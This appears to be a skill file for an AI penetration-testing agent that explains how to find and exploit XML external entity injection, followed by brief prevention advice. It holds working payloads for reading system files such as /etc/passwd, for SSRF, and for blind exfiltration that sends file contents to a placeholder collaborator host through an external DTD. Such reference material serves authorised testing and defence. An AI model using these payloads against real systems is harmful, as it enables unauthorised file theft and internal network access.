---
name: xxe
description: "Find and exploit XML external entity injection: file retrieval, SSRF, blind OAST and error-based exfiltration, XInclude, SVG/office uploads, and content-type conversion. Use when an app parses XML or XML-based formats."
---

# XXE injection

XXE occurs when an XML parser processes attacker-supplied DTD/entity syntax
that loads external files or URLs. Impact ranges from file read to SSRF and RCE
via internal services.

Related skills: `ssrf`, `file-upload`, `api-testing`, `insecure-deserialization`.

## 1. Basic file read

Inject a `DOCTYPE` defining an external entity and reference it in a reflected
data node:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<stockCheck><productId>&xxe;</productId></stockCheck>
```

For Windows, try `file:///c:/windows/win.ini`.

Test each XML data node individually; the parser may substitute entities in one
field but not another.

## 2. XXE to SSRF

Use an external entity with an `http://` URL:

```xml
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://internal.example/"> ]>
```

If the entity is reflected, you get two-way interaction with internal services.
If not, it is a blind SSRF (use OAST).

## 3. Blind XXE

When entity values are not returned:

- **Out-of-band** via an external DTD hosted on your collector:
  ```xml
  <!DOCTYPE foo [ <!ENTITY % xxe SYSTEM "http://COLLABORATOR/evil.dtd"> %xxe; ]>
  ```
  The external DTD can read a file and exfiltrate it:
  ```dtd
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://COLLABORATOR/?x=%file;'>">
  %eval;
  %exfil;
  ```
  (Data must be valid URL/DTD; for multi-line files use PHP `php://filter` or
  error-based techniques.)
- **Error-based**: trigger a parse error that includes file contents, e.g.
  external DTD with an undefined entity containing `%file;`.
- **Local DTD repurposing**: if external DTD loading is blocked, reference a
  local DTD file and redefine an entity to trigger errors/exfil.

## 4. Hidden attack surface

- **XInclude**: when you only control a data value embedded in a server-side XML
  document, use:
  ```xml
  <foo xmlns:xi="http://www.w3.org/2001/XInclude">
    <xi:include parse="text" href="file:///etc/passwd"/>
  </foo>
  ```
- **File uploads**: SVG, DOCX/XLSX, XML-based image formats; if server processes
  XML after upload, inject DOCTYPE/entities.
- **Content-Type conversion**: endpoints expecting form data may accept
  `text/xml` or `application/xml`; resubmit the body as XML.
- **JSON -> XML**: some APIs accept XML representations of JSON endpoints.
- **SOAP**: XML is the body; inject into any parameter.
- **SVG images**: `image/svg+xml` with DOCTYPE.

## 5. Verification

- File read: request a known OS file through the vulnerable field.
- Blind: monitor OAST interactions (DNS/HTTP) and exfiltrated data.
- Ensure you are testing in scope and not causing parser crashes that affect
  availability.

## 6. Prevention

- Disable external entity/DTD resolution and XInclude in the XML parser; use
  secure parser configuration/features (e.g., disallow DOCTYPE, external
  entities, parameter entities).
- Use a less dangerous data format (JSON) where possible.
- Validate/allowlist expected XML schema and input.
- For SVG/office uploads, sanitize or parse with hardened libraries; keep
  libraries patched.
